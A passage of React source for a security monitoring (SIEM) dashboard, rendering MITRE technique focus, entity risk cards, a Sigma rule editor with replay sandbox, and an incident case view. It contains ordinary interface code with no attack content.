                                                background: 'var(--bg-canvas)',
                                                border: '1px solid var(--border-hairline)',
                                              }}
                                            >
                                              <span className={`sbx-badge sbx-badge-${severityRank(ms.severity)}`}>
                                                {ms.severity}
                                              </span>{' '}
                                              {ms.rule_title}
                                            </div>
                                          ))}
                                        </div>
                                      )}
                                      <div className="sbx-m3a-popup-actions">
                                        <button
                                          type="button"
                                          className="sbx-btn sbx-btn-primary sbx-btn-xs"
                                          onClick={() => {
                                            setTechniqueFilter(tech.id);
                                            switchTab('signals', false, { technique: tech.id });
                                          }}
                                        >
                                          Filter Signals by {tech.id}
                                        </button>
                                        <button
                                          type="button"
                                          className="sbx-btn sbx-btn-xs"
                                          onClick={() => switchTab('rules', false)}
                                        >
                                          Rule Studio
                                        </button>
                                      </div>
                                    </PopoverContent>
                                  </Popover>
                                </div>
                              );
                            })}
                          </div>
                        ))}
                      </div>
                    )}
                  </div>
                </div>
              </div>

              {selectedMitreCell && (
                <div key={selectedMitreCell.id} className="sbx-panel sbx-inspector-enter">
                  <div className="sbx-panel-header">
                    <span className="sbx-panel-title">
                      {selectedMitreCell.id}: {selectedMitreCell.name}
                    </span>
                    <div style={{ display: 'flex', gap: 8 }}>
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-primary sbx-btn-xs"
                        onClick={() => {
                          setTechniqueFilter(selectedMitreCell.id);
                          switchTab('signals', false, { technique: selectedMitreCell.id });
                        }}
                      >
                        Filter Signals Queue by {selectedMitreCell.id}
                      </button>
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-xs"
                        aria-label="Close technique focus"
                        onClick={() => {
                          setSelectedMitreCell(null);
                          onSyncRoute?.({ tab: 'mitre', technique: null, replace: true });
                        }}
                      >
                        <IconClose size={12} />
                      </button>
                    </div>
                  </div>
                  <div className="sbx-panel-body mono" style={{ fontSize: 12 }}>
                    <strong>{formatNumber(selectedMitreCell.rule_count, 0)}</strong>{' '}
                    {selectedMitreCell.rule_count === 1 ? 'rule' : 'rules'} covering technique,{' '}
                    <strong>{formatNumber(selectedMitreCell.active_signals, 0)}</strong> active{' '}
                    {selectedMitreCell.active_signals === 1 ? 'signal' : 'signals'}
                  </div>
                </div>
              )}
            </div>
          )}
        </TabsPanel>

        {/* 3. ENTITY RISK LEADERBOARD */}
        <TabsPanel value="entities">
          {tab === 'entities' && (
            <div
              key="entities"
              className="sbx-panel sbx-tab-stage sbx-section-dim"
              data-instant={tabInstant ? 'true' : 'false'}
              data-refreshing={entitiesLoading && entities !== null ? 'true' : 'false'}
            >
              <div className="sbx-panel-header">
                <span className="sbx-panel-title">Entity risk</span>
                <div style={{ display: 'flex', alignItems: 'center', gap: 8, flexWrap: 'wrap' }}>
                  {entitySelection.selected.length > 0 && (
                    <>
                      <span className="mono" style={{ fontSize: 11.5, color: 'var(--accent-cyan)' }}>
                        {entitySelection.selected.length} selected
                      </span>
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-primary sbx-btn-xs"
                        onClick={() => {
                          const ids = entitySelection.selected.map((k) => k.split(':').slice(1).join(':'));
                          onPivotExplorer(
                            `logs | search "${ids[0]}" | sort by timestamp desc | limit 200`
                          );
                        }}
                      >
                        Investigate Selected
                      </button>
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-xs"
                        onClick={() => entitySelection.setSelected([])}
                      >
                        Clear
                      </button>
                    </>
                  )}
                  {entitiesLoading && entities !== null && <SectionSpinner label="Loading" />}
                </div>
              </div>
              <div
                className="sbx-panel-body"
                style={{
                  display: 'grid',
                  gridTemplateColumns: 'repeat(auto-fill, minmax(min(280px, 100%), 1fr))',
                  gap: 12,
                  minHeight: 160,
                }}
              >
                {entities === null && entitiesLoading ? (
                  Array.from({ length: 4 }, (_, idx) => (
                    <SkeletonBar key={idx} width="100%" height={134} radius={7} />
                  ))
                ) : entityList.length === 0 ? (
                  <div style={{ display: 'flex', alignItems: 'center', gap: 8, color: 'var(--text-muted)', fontSize: 12 }}>
                    <span>No elevated-risk entities.</span>
                    <button type="button" className="sbx-btn sbx-btn-xs" onClick={() => switchTab('signals')}>
                      View signals
                    </button>
                  </div>
                ) : (
                  entityList.map((ent) => {
                    const entKey = `${ent.entity_type}:${ent.entity_id}`;
                    const isEntSelected = entitySelection.isSelected(entKey);
                    const clamped = Math.max(0, Math.min(100, ent.score));
                    const angle = (clamped / 100) * Math.PI;
                    const endX = 60 - 44 * Math.cos(angle);
                    const endY = 58 - 44 * Math.sin(angle);
                    const gaugeColor =
                      clamped >= 75
                        ? 'var(--sev-critical)'
                        : clamped >= 45
                        ? 'var(--sev-high)'
                        : 'var(--accent-cyan)';
                    const relatedSignals = signalList.filter(
                      (s) => s.entity_id === ent.entity_id
                    );
                    const cardRovingProps = entityRoving.getItemProps<HTMLDivElement>(entKey, {
                      preferred: isEntSelected,
                    });

                    return (
                      <Menu key={entKey}>
                        <MenuContextTrigger
                          render={
                            <div
                              className="sbx-m3a-entity-card sbx-fade-in"
                              data-selected={isEntSelected ? 'true' : 'false'}
                              {...cardRovingProps}
                            >
                              <div
                                style={{
                                  display: 'flex',
                                  justifyContent: 'space-between',
                                  alignItems: 'center',
                                  gap: 8,
                                  minWidth: 0,
                                }}
                              >
                                <div style={{ minWidth: 0 }}>
                                  <div style={{ display: 'flex', alignItems: 'center', gap: 6 }}>
                                    <input
                                      type="checkbox"
                                      className="sbx-checkbox"
                                      aria-label={`Select entity ${entKey}`}
                                      checked={isEntSelected}
                                      onChange={() => entitySelection.toggle(entKey)}
                                    />
                                    <span className="sbx-badge sbx-badge-low">{ent.entity_type}</span>
                                  </div>
                                  <div
                                    className="mono sbx-wrap-anywhere"
                                    style={{ fontWeight: 600, fontSize: 13.5, marginTop: 4 }}
                                  >
                                    {ent.entity_id}
                                  </div>
                                  <Tooltip content={`Filter signals for ${ent.entity_id}`}>
                                    <button
                                      type="button"
                                      className="sbx-m3a-kpi-hover-trigger mono"
                                      style={{
                                        fontSize: 11,
                                        color: 'var(--text-muted)',
                                        minHeight: 20,
                                        cursor: 'pointer',
                                      }}
                                      onClick={() => {
                                        const q = `entity_id == "${ent.entity_id}"`;
                                        setSignalSiqlFilter(q);
                                        switchTab('signals', false, { filter: q });
                                      }}
                                    >
                                      {formatCompactCount(ent.signal_count)} correlated{' '}
                                      {ent.signal_count === 1 ? 'signal' : 'signals'}
                                    </button>
                                  </Tooltip>
                                </div>

                                <HoverCard>
                                  <HoverCardTrigger
                                    stopPropagation
                                    render={
                                      <button
                                        type="button"
                                        className="sbx-m3a-gauge-btn"
                                        aria-label={`${clamped.toFixed(1)} — Risk score drivers for ${ent.entity_id}`}
                                      />
                                    }
                                  >
                                    <svg viewBox="0 0 120 68" style={{ width: 112, height: 64, flexShrink: 0 }}>
                                      <path
                                        d="M 16 58 A 44 44 0 0 1 104 58"
                                        fill="none"
                                        stroke="var(--bg-elevated)"
                                        strokeWidth={9}
                                        strokeLinecap="round"
                                      />
                                      {clamped > 0 && (
                                        <path
                                          d={`M 16 58 A 44 44 0 0 1 ${endX.toFixed(1)} ${endY.toFixed(1)}`}
                                          fill="none"
                                          stroke={gaugeColor}
                                          strokeWidth={9}
                                          strokeLinecap="round"
                                        />
                                      )}
                                      <text
                                        x={60}
                                        y={54}
                                        textAnchor="middle"
                                        fill={gaugeColor}
                                        fontWeight={600}
                                        fontSize={16}
                                        fontFamily="var(--font-mono)"
                                      >
                                        {clamped.toFixed(1)}
                                      </text>
                                    </svg>
                                  </HoverCardTrigger>
                                  <HoverCardContent stopPropagation side="top" align="end">
                                    <HoverCardArrow />
                                    <div className="sbx-ui-card-meta">
                                      <div className="sbx-ui-card-title">
                                        Risk Score Drivers — {ent.entity_id}
                                      </div>
                                      <div className="sbx-m3a-kv-grid">
                                        <span className="sbx-m3a-kv-key">Composite Score</span>
                                        <span className="sbx-m3a-kv-val">{clamped.toFixed(1)} / 100</span>
                                        <span className="sbx-m3a-kv-key">Correlated Signals</span>
                                        <span className="sbx-m3a-kv-val">{ent.signal_count}</span>
                                        <span className="sbx-m3a-kv-key">Triggering Rules</span>
                                        <span className="sbx-m3a-kv-val">
                                          {(ent.recent_rules ?? []).length}
                                        </span>
                                        <span className="sbx-m3a-kv-key">Last Activity</span>
                                        <span className="sbx-m3a-kv-val">
                                          {formatNsTimestamp(ent.last_seen_ts)}
                                        </span>
                                      </div>
                                    </div>
                                  </HoverCardContent>
                                </HoverCard>
                              </div>

                              <div className="sbx-pill-row">
                                {(ent.recent_rules ?? []).map((r) => (
                                  <Tooltip key={r} content={`Inspect rule ${r} in Studio`}>
                                    <button
                                      type="button"
                                      className="sbx-badge sbx-badge-high"
                                      aria-label={`${r} — Inspect rule in Studio for ${entKey}`}
                                      style={{
                                        maxWidth: '100%',
                                        overflow: 'hidden',
                                        textOverflow: 'ellipsis',
                                        display: 'inline-block',
                                        cursor: 'pointer',
                                      }}
                                      onClick={() => switchTab('rules', false, { ruleId: r })}
                                    >
                                      {r}
                                    </button>
                                  </Tooltip>
                                ))}
                              </div>

                              <div
                                style={{
                                  display: 'flex',
                                  justifyContent: 'space-between',
                                  alignItems: 'center',
                                  gap: 6,
                                  flexWrap: 'wrap',
                                }}
                              >
                                <span
                                  className="mono"
                                  style={{ fontSize: 10.5, color: 'var(--text-muted)' }}
                                  title={formatNsTimestamp(ent.last_seen_ts)}
                                >
                                  Last seen: {formatNsTimestamp(ent.last_seen_ts).slice(0, 19)} UTC
                                </span>
                                <div style={{ display: 'flex', alignItems: 'center', gap: 4 }}>
                                  <Popover>
                                    <PopoverTrigger
                                      stopPropagation
                                      render={
                                        <button
                                          type="button"
                                          className="sbx-m3a-info-chip-btn"
                                          aria-label={`Inspect blast radius for ${ent.entity_id}`}
                                        />
                                      }
                                    >
                                      Blast radius
                                    </PopoverTrigger>
                                    <PopoverContent stopPropagation side="top" align="end">
                                      <PopoverArrow />
                                      <div className="sbx-m3a-popup-head">
                                        <PopoverTitle>Blast Radius: {entKey}</PopoverTitle>
                                        <PopoverClose aria-label={`Close ${ent.entity_id} blast radius`}>
                                          <IconClose size={11} />
                                        </PopoverClose>
                                      </div>
                                      <PopoverDescription>
                                        {relatedSignals.length > 0
                                          ? `${relatedSignals.length} active signals in queue for this entity.`
                                          : `${ent.signal_count} historical correlated signals across ${(ent.recent_rules ?? []).length} rules.`}
                                      </PopoverDescription>
                                      {relatedSignals.slice(0, 3).map((rs) => (
                                        <div
                                          key={rs.id}
                                          className="mono"
                                          style={{
                                            fontSize: 11,
                                            marginTop: 6,
                                            padding: '4px 6px',
                                            background: 'var(--bg-canvas)',
                                            border: '1px solid var(--border-hairline)',
                                            borderRadius: 4,
                                          }}
                                        >
                                          [{rs.severity}] {rs.rule_title}
                                        </div>
                                      ))}
                                      <div className="sbx-m3a-popup-actions">
                                        <button
                                          type="button"
                                          className="sbx-btn sbx-btn-primary sbx-btn-xs"
                                          onClick={() => {
                                            setSignalSiqlFilter(`entity_id == "${ent.entity_id}"`);
                                            switchTab('signals', false, {
                                              filter: `entity_id == "${ent.entity_id}"`,
                                            });
                                          }}
                                        >
                                          Filter Signals
                                        </button>
                                        <button
                                          type="button"
                                          className="sbx-btn sbx-btn-xs"
                                          onClick={() =>
                                            onPivotExplorer(
                                              `logs | search "${ent.entity_id}" | sort by timestamp desc | limit 200`
                                            )
                                          }
                                        >
                                          Open Explorer
                                        </button>
                                      </div>
                                    </PopoverContent>
                                  </Popover>
                                  <button
                                    type="button"
                                    className="sbx-btn sbx-btn-xs"
                                    aria-label={`Investigate ${ent.entity_type} ${ent.entity_id}`}
                                    onClick={() =>
                                      onPivotExplorer(
                                        `logs | search "${ent.entity_id}" | sort by timestamp desc | limit 200`
                                      )
                                    }
                                  >
                                    Investigate
                                  </button>
                                  <MenuTrigger
                                    stopPropagation
                                    render={
                                      <button
                                        type="button"
                                        className="sbx-btn sbx-btn-xs"
                                        aria-label={`Entity actions for ${ent.entity_id}`}
                                      />
                                    }
                                  >
                                    <IconMoreVertical size={12} />
                                  </MenuTrigger>
                                </div>
                              </div>
                            </div>
                          }
                        />
                        <MenuContent stopPropagation>
                          <MenuGroup>
                            <MenuGroupLabel>{entKey}</MenuGroupLabel>
                            <MenuItem
                              onSelect={() =>
                                onPivotExplorer(
                                  `logs | search "${ent.entity_id}" | sort by timestamp desc | limit 200`
                                )
                              }
                            >
                              Investigate in Explorer
                            </MenuItem>
                            <MenuItem
                              onSelect={() => {
                                const q = `entity_id == "${ent.entity_id}"`;
                                setSignalSiqlFilter(q);
                                switchTab('signals', false, { filter: q });
                              }}
                            >
                              Filter Signals for Entity
                            </MenuItem>
                            <MenuItem onSelect={() => entitySelection.toggle(entKey)}>
                              {isEntSelected ? 'Deselect Entity' : 'Select Entity'}
                            </MenuItem>
                            <MenuItem onSelect={() => copyTextToClipboard(ent.entity_id, 'Entity ID')}>
                              Copy Entity ID
                            </MenuItem>
                          </MenuGroup>
                        </MenuContent>
                      </Menu>
                    );
                  })
                )}
              </div>
            </div>
          )}
        </TabsPanel>

        {/* 4. RULE STUDIO & LIVE REPLAY SANDBOX */}
        <TabsPanel value="rules">
          {tab === 'rules' && (
            <Resizable
              key="rules"
              orientation={isCompactSplit ? 'vertical' : 'horizontal'}
              autoSaveId="siembox:siem-rules-split"
              className="sbx-rules-split sbx-m3a-resizable-split sbx-tab-stage"
              data-instant={tabInstant ? 'true' : 'false'}
            >
              <ResizablePanel id="siem-rules-list" defaultSize={28} minSize={18} maxSize={48} collapsible>
                <div
                  className="sbx-panel sbx-split-pane sbx-section-dim"
                  data-refreshing={rulesLoading && rules !== null ? 'true' : 'false'}
                >
                  <div className="sbx-panel-header">
                    <span className="sbx-panel-title">
                      Detection rules ({rules === null && rulesLoading ? '…' : ruleList.length})
                    </span>
                  </div>
                  <div className="sbx-split-scroll" style={{ minHeight: 200 }}>
                    {rules === null && rulesLoading ? (
                      <ListSkeleton rows={4} />
                    ) : (
                      ruleList.map((r) => {
                        const isActiveRule = ruleYaml === r.yaml_body || selectedRuleId === r.id;
                        const rProps = ruleRoving.getItemProps<HTMLButtonElement>(r.id, {
                          preferred: isActiveRule,
                          props: {
                            onClick: () => {
                              ruleRoving.remember(r.id);
                              userEditedYamlRef.current = false;
                              setSelectedRuleId(r.id);
                              setRuleYaml(r.yaml_body);
                              onSyncRoute?.({ tab: 'rules', ruleId: r.id, replace: false });
                            },
                          },
                        });
                        return (
                          <HoverCard key={r.id}>
                            <HoverCardTrigger
                              render={
                                <button
                                  type="button"
                                  className={`sbx-list-item ${isActiveRule ? 'active' : ''}`}
                                  {...rProps}
                                />
                              }
                            >
                              <div style={{ fontWeight: 600, fontSize: 12 }}>{r.title}</div>
                              <div style={{ display: 'flex', gap: 5, marginTop: 5, flexWrap: 'wrap' }}>
                                <span className={`sbx-badge sbx-badge-${severityRank(r.level)}`}>
                                  {r.level}
                                </span>
                                <span className="sbx-badge sbx-badge-low">{r.type}</span>
                                {r.builtin && <span className="sbx-badge sbx-badge-ok">builtin</span>}
                                {!r.enabled && <span className="sbx-badge sbx-badge-low">disabled</span>}
                              </div>
                            </HoverCardTrigger>
                            <HoverCardContent side="right" align="start">
                              <HoverCardArrow />
                              <div className="sbx-ui-card-meta">
                                <div className="sbx-ui-card-title">{r.title}</div>
                                <div className="sbx-m3a-kv-grid">
                                  <span className="sbx-m3a-kv-key">Rule ID</span>
                                  <span className="sbx-m3a-kv-val">{r.id}</span>
                                  <span className="sbx-m3a-kv-key">Engine Type</span>
                                  <span className="sbx-m3a-kv-val">{r.type}</span>
                                  <span className="sbx-m3a-kv-key">Status</span>
                                  <span className="sbx-m3a-kv-val">
                                    {r.enabled ? 'Enabled' : 'Disabled'}
                                  </span>
                                  <span className="sbx-m3a-kv-key">MITRE</span>
                                  <span className="sbx-m3a-kv-val">
                                    {(r.mitre_techniques ?? []).join(', ') || 'none'}
                                  </span>
                                </div>
                              </div>
                            </HoverCardContent>
                          </HoverCard>
                        );
                      })
                    )}
                  </div>
                </div>
              </ResizablePanel>

              <ResizableHandle aria-label="Resize detection rules list and rule studio" />

              <ResizablePanel id="siem-rules-editor" defaultSize={72} minSize={40}>
                <div className="sbx-panel sbx-split-pane">
                  <div className="sbx-panel-header">
                    <div style={{ display: 'flex', alignItems: 'center', gap: 8, flexWrap: 'wrap' }}>
                      <span className="sbx-panel-title">Sigma rule &amp; replay sandbox</span>
                      <Popover>
                        <PopoverTrigger
                          render={
                            <button
                              type="button"
                              className="sbx-m3a-info-chip-btn"
                              aria-label="Inspect rule metadata"
                            />
                          }
                        >
                          <IconEye size={10} />
                          Rule metadata
                        </PopoverTrigger>
                        <PopoverContent side="bottom" align="start">
                          <PopoverArrow />
                          <div className="sbx-m3a-popup-head">
                            <PopoverTitle>{parsedRuleMeta.title}</PopoverTitle>
                            <PopoverClose aria-label="Close rule metadata">
                              <IconClose size={11} />
                            </PopoverClose>
                          </div>
                          <div className="sbx-m3a-kv-grid">
                            <span className="sbx-m3a-kv-key">Rule ID</span>
                            <span className="sbx-m3a-kv-val">{parsedRuleMeta.id}</span>
                            <span className="sbx-m3a-kv-key">Level / Status</span>
                            <span className="sbx-m3a-kv-val">
                              {parsedRuleMeta.level} · {parsedRuleMeta.status}
                            </span>
                            <span className="sbx-m3a-kv-key">Correlation</span>
                            <span className="sbx-m3a-kv-val">
                              {parsedRuleMeta.correlationType} (window {parsedRuleMeta.window}, group{' '}
                              {parsedRuleMeta.groupBy})
                            </span>
                            <span className="sbx-m3a-kv-key">Tags</span>
                            <span className="sbx-m3a-kv-val">
                              {parsedRuleMeta.tags.join(', ') || '—'}
                            </span>
                          </div>
                        </PopoverContent>
                      </Popover>

                      <Popover>
                        <PopoverTrigger
                          render={
                            <button
                              type="button"
                              className="sbx-m3a-info-chip-btn"
                              aria-label="Replay guide — How rule replay works"
                            />
                          }
                        >
                          Replay guide
                        </PopoverTrigger>
                        <PopoverContent side="bottom" align="start">
                          <PopoverArrow />
                          <div className="sbx-m3a-popup-head">
                            <PopoverTitle>Sandbox Correlation Replay</PopoverTitle>
                            <PopoverClose aria-label="Close replay guide">
                              <IconClose size={11} />
                            </PopoverClose>
                          </div>
                          <PopoverDescription>
                            Replay parses the Sigma YAML detection blocks, evaluates sample spans and
                            logs in memory against the correlation window and group_by keys, and
                            returns step-by-step diagnostics without writing to production storage.
                          </PopoverDescription>
                        </PopoverContent>
                      </Popover>
                    </div>

                    <div style={{ display: 'flex', gap: 8, flexWrap: 'wrap' }}>
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-xs"
                        onClick={handleLoadSampleAttack}
                      >
                        <IconZap size={11} /> Load Sample Attack Fixtures
                      </button>
                      {selectedRuleObj && selectedRuleObj.enabled && (
                        <button
                          type="button"
                          className="sbx-btn sbx-btn-danger sbx-btn-xs"
                          disabled={isDemo}
                          title={isDemo ? 'Read-only demo: sign in as admin to disable rules' : undefined}
                          onClick={() => setPendingDisableRule(selectedRuleObj)}
                        >
                          <IconBan size={11} /> Disable Rule
                        </button>
                      )}
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-xs"
                        disabled={isDemo}
                        title={isDemo ? 'Read-only demo: sign in as admin to save rules' : undefined}
                        onClick={() => void handleSaveRule(true)}
                      >
                        <IconCheck size={11} /> Save Rule
                      </button>
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-primary sbx-btn-xs"
                        onClick={() => void handleRunReplay()}
                        disabled={replaying}
                      >
                        <IconPlay size={12} /> {replaying ? 'Replaying…' : 'Run Replay'}
                      </button>
                    </div>
                  </div>

                  <div
                    className="sbx-panel-body sbx-split-scroll"
                    style={{ display: 'grid', alignContent: 'start', gap: 10 }}
                  >
                    <label style={{ display: 'grid', gap: 4 }}>
                      <span style={{ fontSize: 11.5, fontWeight: 500, color: 'var(--text-secondary)' }}>
                        Sigma rule YAML
                      </span>
                      <CodeEditor
                        ariaLabel="Sigma Rule YAML"
                        language="yaml"
                        rows={11}
                        readOnly={isDemo}
                        value={ruleYaml}
                        onChange={(nextVal) => {
                          userEditedYamlRef.current = true;
                          setRuleYaml(nextVal);
                        }}
                      />
                    </label>

                    <div className="sbx-two-col">
                      <label style={{ display: 'grid', gap: 4 }}>
                        <span
                          style={{ fontSize: 11.5, fontWeight: 500, color: 'var(--text-secondary)' }}
                        >
                          Sample spans (JSON)
                        </span>
                        <CodeEditor
                          ariaLabel="Sample Spans JSON"
                          language="json"
                          rows={6}
                          readOnly={isDemo}
                          value={spansJson}
                          onChange={setSpansJson}
                        />
                      </label>
                      <label style={{ display: 'grid', gap: 4 }}>
                        <span
                          style={{ fontSize: 11.5, fontWeight: 500, color: 'var(--text-secondary)' }}
                        >
                          Sample logs (JSON)
                        </span>
                        <CodeEditor
                          ariaLabel="Sample Logs JSON"
                          language="json"
                          rows={6}
                          readOnly={isDemo}
                          value={logsJson}
                          onChange={setLogsJson}
                        />
                      </label>
                    </div>

                    {replayResult && (
                      <div
                        className="sbx-inspector-enter"
                        style={{
                          padding: 12,
                          borderRadius: 6,
                          background: 'var(--bg-canvas)',
                          border: '1px solid var(--border-strong)',
                          display: 'grid',
                          gap: 8,
                        }}
                      >
                        <div style={{ display: 'flex', alignItems: 'center', gap: 6 }}>
                          <span
                            className={`sbx-badge ${
                              replayResult.valid ? 'sbx-badge-ok' : 'sbx-badge-high'
                            }`}
                          >
                            {replayResult.valid ? 'Valid YAML' : 'Invalid rule'}
                          </span>
                          <span
                            className={`sbx-badge ${
                              replayResult.matched_count > 0 ? 'sbx-badge-critical' : 'sbx-badge-low'
                            }`}
                          >
                            {replayResult.matched_count} matched
                          </span>
                        </div>

                        {(replayResult.diagnostics ?? []).length > 0 && (
                          <div>
                            <div style={{ fontSize: 11.5, color: 'var(--text-muted)', marginBottom: 4 }}>
                              Correlation diagnostics
                            </div>
                            <ul className="mono" style={{ margin: 0, paddingLeft: 18, fontSize: 11.5 }}>
                              {replayResult.diagnostics.map((d, idx) => (
                                <li key={idx} style={{ marginBottom: 3, color: 'var(--accent-cyan)' }}>
                                  {d}
                                </li>
                              ))}
                            </ul>
                          </div>
                        )}

                        {(replayResult.signals ?? []).map((sig) => (
                          <div
                            key={sig.id}
                            style={{
                              padding: '8px 10px',
                              borderRadius: 5,
                              background: 'var(--sev-critical-dim)',
                              border: '1px solid rgba(244, 63, 94, 0.4)',
                            }}
                          >
                            <div style={{ fontWeight: 600 }}>{sig.rule_title}</div>
                            <div className="mono" style={{ fontSize: 11.5 }}>
                              {sig.summary}
                            </div>
                          </div>
                        ))}
                      </div>
                    )}
                  </div>
                </div>
              </ResizablePanel>
            </Resizable>
          )}
        </TabsPanel>

        {/* 5. INVESTIGATION CASEBOARD */}
        <TabsPanel value="cases">
          {tab === 'cases' && (
            <Resizable
              key="cases"
              orientation={isCompactSplit ? 'vertical' : 'horizontal'}
              autoSaveId="siembox:siem-cases-split"
              className="sbx-traces-split sbx-m3a-resizable-split sbx-tab-stage"
              data-instant={tabInstant ? 'true' : 'false'}
            >
              <ResizablePanel id="siem-cases-list" defaultSize={30} minSize={18} maxSize={48} collapsible>
                <div
                  className="sbx-panel sbx-split-pane sbx-section-dim"
                  data-refreshing={casesLoading && cases !== null ? 'true' : 'false'}
                >
                  <div className="sbx-panel-header">
                    <span className="sbx-panel-title">
                      Incident cases ({cases === null && casesLoading ? '…' : caseList.length})
                    </span>
                  </div>
                  <div className="sbx-split-scroll" style={{ minHeight: 180 }}>
                    {cases === null && casesLoading ? (
                      <ListSkeleton rows={4} />
                    ) : caseList.length === 0 ? (
                      <div style={{ padding: 24, textAlign: 'center', color: 'var(--text-muted)', display: 'grid', gap: 8, justifyItems: 'center' }}>
                        <span>No incident cases open.</span>
                        <button type="button" className="sbx-btn sbx-btn-xs" onClick={() => switchTab('signals')}>
                          Triage signals
                        </button>
                      </div>
                    ) : (
                      caseList.map((c) => {
                        const isCaseSelected = selectedCaseId === c.id;
                        const cProps = caseRoving.getItemProps<HTMLButtonElement>(c.id, {
                          preferred: isCaseSelected,
                          props: {
                            onClick: () => {
                              caseRoving.remember(c.id);
                              setSelectedCaseId(c.id);
                              onSyncRoute?.({ tab: 'cases', caseId: c.id, replace: false });
                            },
                          },
                        });
                        return (
                          <HoverCard key={c.id}>
                            <HoverCardTrigger
                              render={
                                <button
                                  type="button"
                                  className={`sbx-list-item ${isCaseSelected ? 'active' : ''}`}
                                  {...cProps}
                                />
                              }
                            >
                              <div style={{ fontWeight: 600 }}>{c.title}</div>
                              <div style={{ display: 'flex', gap: 6, marginTop: 5 }}>
                                <span className={`sbx-badge sbx-badge-${severityRank(c.severity)}`}>
                                  {c.severity}
                                </span>
                                <span className="sbx-badge sbx-badge-low">{c.status}</span>
                              </div>
                            </HoverCardTrigger>
                            <HoverCardContent side="right" align="start">
                              <HoverCardArrow />
                              <div className="sbx-ui-card-meta">
                                <div className="sbx-ui-card-title">{c.title}</div>
                                <div className="sbx-m3a-kv-grid">
                                  <span className="sbx-m3a-kv-key">Assignee</span>
                                  <span className="sbx-m3a-kv-val">{c.assignee || 'unassigned'}</span>
                                  <span className="sbx-m3a-kv-key">Signals</span>
                                  <span className="sbx-m3a-kv-val">{(c.signal_ids ?? []).length}</span>
                                  <span className="sbx-m3a-kv-key">Traces</span>
                                  <span className="sbx-m3a-kv-val">{(c.trace_ids ?? []).length}</span>
                                  <span className="sbx-m3a-kv-key">Updated</span>
                                  <span className="sbx-m3a-kv-val">
                                    {formatNsTimestamp(c.updated_at)}
                                  </span>
                                </div>
                              </div>
                            </HoverCardContent>
                          </HoverCard>
                        );
                      })
                    )}
                  </div>
                </div>
              </ResizablePanel>

              <ResizableHandle aria-label="Resize incident cases list and case inspector" />

              <ResizablePanel id="siem-cases-detail" defaultSize={70} minSize={40}>
                <div
                  className="sbx-panel sbx-split-pane sbx-section-dim"
                  data-refreshing={caseDetailLoading && caseDetail !== null ? 'true' : 'false'}
                >
                  {(caseDetailLoading || casesLoading) && !caseDetail ? (
                    <div
                      className="sbx-panel-body sbx-split-scroll"
                      style={{ display: 'grid', alignContent: 'start', gap: 12 }}
                    >
                      <SkeletonBar width="55%" height={18} />
                      <SkeletonBar width="80%" height={13} />
                      <SkeletonBar width="100%" height={72} radius={6} />
                    </div>
                  ) : !caseDetail ? (
                    <div
                      className="sbx-split-scroll"
                      style={{ padding: 26, color: 'var(--text-muted)', textAlign: 'center' }}
                    >
                      Select an investigation case to inspect linked signals, traces, IOCs, and analyst timeline.
                    </div>
                  ) : (
                    <div
                      key={caseDetail.case.id}
                      className="sbx-panel-body sbx-split-scroll sbx-fade-in"
                      style={{ display: 'grid', alignContent: 'start', gap: 12 }}
                    >
                      <div
                        style={{
                          display: 'flex',
                          justifyContent: 'space-between',
                          gap: 10,
                          flexWrap: 'wrap',
                        }}
                      >
                        <div>
                          <h2 style={{ margin: 0, fontSize: 15 }}>{caseDetail.case.title}</h2>
                          <div style={{ fontSize: 12, color: 'var(--text-secondary)', marginTop: 3 }}>
                            {caseDetail.case.description}
                          </div>
                        </div>
                        <div style={{ display: 'flex', gap: 6, flexWrap: 'wrap' }}>
                          {(
                            [
                              { id: 'open', label: 'Open' },
                              { id: 'investigating', label: 'Investigating' },
                              { id: 'resolved', label: 'Resolved' },
                              { id: 'false_positive', label: 'False positive' },
                            ] as Array<{ id: CaseStatus; label: string }>
                          ).map((st) => (
                            <button
                              key={st.id}
                              type="button"
                              disabled={isDemo}
                              title={isDemo ? 'Read-only demo: sign in as admin to update case status' : undefined}
                              className={`sbx-btn sbx-btn-xs ${
                                caseDetail.case.status === st.id ? 'sbx-btn-primary' : ''
                              }`}
                              onClick={() => void handleCaseStatus(caseDetail.case.id, st.id)}
                            >
                              {st.label}
                            </button>
                          ))}
                        </div>
                      </div>

                      <div style={{ display: 'flex', gap: 8, flexWrap: 'wrap', alignItems: 'center' }}>
                        {(caseDetail.case.ioc_tags ?? []).map((ioc) => (
                          <Popover key={ioc}>
                            <PopoverTrigger
                              render={
                                <button
                                  type="button"
                                  className="sbx-badge sbx-badge-critical"
                                  style={{ cursor: 'pointer' }}
                                  aria-label={`Inspect IOC ${ioc}`}
                                />
                              }
                            >
                              IOC {ioc}
                            </PopoverTrigger>
                            <PopoverContent side="bottom" align="start">
                              <PopoverArrow />
                              <div className="sbx-m3a-popup-head">
                                <PopoverTitle>IOC Tag: {ioc}</PopoverTitle>
                                <PopoverClose aria-label={`Close IOC ${ioc}`}>
                                  <IconClose size={11} />
                                </PopoverClose>
                              </div>
                              <PopoverDescription>
                                Pivot to telemetry Explorer or copy IOC identifier.
                              </PopoverDescription>
                              <div className="sbx-m3a-popup-actions">
                                <button
                                  type="button"
                                  className="sbx-btn sbx-btn-primary sbx-btn-xs"
                                  onClick={() =>
                                    onPivotExplorer(
                                      `logs | search "${ioc.split(':').slice(1).join(':') || ioc}" | sort by timestamp desc | limit 200`
                                    )
                                  }
                                >
                                  Search in Explorer
                                </button>
                                <button
                                  type="button"
                                  className="sbx-btn sbx-btn-xs"
                                  onClick={() => copyTextToClipboard(ioc, 'IOC')}
                                >
                                  Copy IOC
                                </button>
                              </div>
                            </PopoverContent>
                          </Popover>
                        ))}
                        {(caseDetail.case.trace_ids ?? []).map((tid) => (
                          <button
                            key={tid}
                            type="button"
                            className="sbx-btn sbx-btn-xs mono"
                            onClick={() => onJumpToTrace(tid)}
                          >
                            Linked Trace {tid.slice(0, 10)}…
                          </button>
                        ))}
                      </div>

                      <div
                        style={{
                          borderTop: '1px solid var(--border-hairline)',
                          paddingTop: 10,
                          display: 'grid',
                          gap: 8,
                        }}
                      >
                        <div className="sbx-panel-title">Analyst timeline</div>
                        <Timeline aria-label="Case analyst timeline" orientation="vertical">
                          <TimelineItem
                            value={`opened-${caseDetail.case.id}`}
                            status="complete"
                          >
                            <TimelineMarker />
